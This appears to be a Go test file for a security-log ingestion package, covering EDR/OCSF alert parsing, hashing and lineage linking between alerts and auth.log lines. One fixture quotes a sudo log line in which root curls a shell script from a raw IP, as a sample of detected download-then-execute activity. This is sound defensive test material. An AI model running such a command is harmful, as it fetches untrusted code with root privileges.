package endpoint

import (
	"crypto/sha256"
	"encoding/hex"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestExternalAlertV1AndOCSF(t *testing.T) {
	p := extDir + "external-alert-v1.jsonl"
	if f, err := Sniff(p); err != nil || f != FormatExternalAlertV1 {
		t.Fatalf("sniff %q %v", f, err)
	}
	res, err := Load(p, FormatAuto)
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Records) != 2 || res.Skipped != 3 {
		t.Fatalf("records %d skipped %d problems %v", len(res.Records), res.Skipped, res.Problems)
	}
	data, _ := os.ReadFile(p)
	lines := strings.Split(string(data), "\n")
	v1, ocsf := res.Records[0], res.Records[1]
	if v1.Ref != "external-alert-v1.jsonl:1" {
		v1, ocsf = ocsf, v1 // records come back in time order
	}
	if got := AlertMeta(v1); got != (Alert{"example-edr", "2.3.1", "EDR-1001", "Agent CLI spawned curl to raw IP", "", "high", ""}) {
		t.Errorf("v1 meta %+v", got)
	}
	if got := AlertMeta(ocsf); got != (Alert{"example-xdr", "9.1", "AN-9", "Download then execute", "", "medium", ""}) {
		t.Errorf("ocsf meta %+v", got)
	}
	sum := sha256.Sum256([]byte(lines[0]))
	if !IsExternalAlert(v1) || v1.Ref != "external-alert-v1.jsonl:1" || v1.Host != "web-01" || v1.AlertSHA256 != hex.EncodeToString(sum[:]) {
		t.Errorf("v1 record %+v", v1)
	}
	if v1.Lineage != LineageOf("Oct 25 10:00:05 web-01 sudo:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/curl -s http://203.0.113.9/x.sh") {
		t.Error("v1 lineage is not the raw.message line")
	}
	if ocsf.Time.UnixMilli() != 1761386410000 || ocsf.Lineage != LineageOf("synthetic raw event") || ocsf.Operation != "AN-9" {
		t.Errorf("ocsf record %+v", ocsf)
	}
}

// An alert quoting a log line and that log line share a lineage key, so
// correlation counts them as one record.
func TestAssignLineageLinksAlertToItsSourceLine(t *testing.T) {
	dir := t.TempDir()
	src := filepath.Join(dir, "auth.log")
	line := "Oct 25 10:00:00 web-01 sshd[4242]: Accepted password for deploy from 203.0.113.9 port 51234 ssh2"
	os.WriteFile(src, []byte("Oct 25 09:59:00 web-01 sshd[1]: Server listening\n"+line+"\r\n"), 0o600)
	alerts := filepath.Join(dir, "alerts.json")
	os.WriteFile(alerts, []byte(`{"timestamp":"2026-10-25T10:00:00.000+0000","rule":{"level":3,"id":"5715"},"agent":{"name":"web-01"},"manager":{"name":"m"},"decoder":{"name":"sshd"},"full_log":"`+line+`"}`+"\n"), 0o600)
	var recs []Record
	for _, p := range []string{src, alerts} {
		lr, err := Load(p, FormatAuto)
		if err != nil {
			t.Fatal(err)
		}
		recs = append(recs, lr.Records...)
	}
	AssignLineage(recs)
	var alert, native *Record
	for i := range recs {
		if IsExternalAlert(recs[i]) {
			alert = &recs[i]
		} else if recs[i].Ref == "auth.log:2" {
			native = &recs[i]
		}
	}
	if alert == nil || native == nil || alert.Lineage == "" || alert.Lineage != native.Lineage {
		t.Fatalf("alert %+v native %+v", alert, native)
	}
}
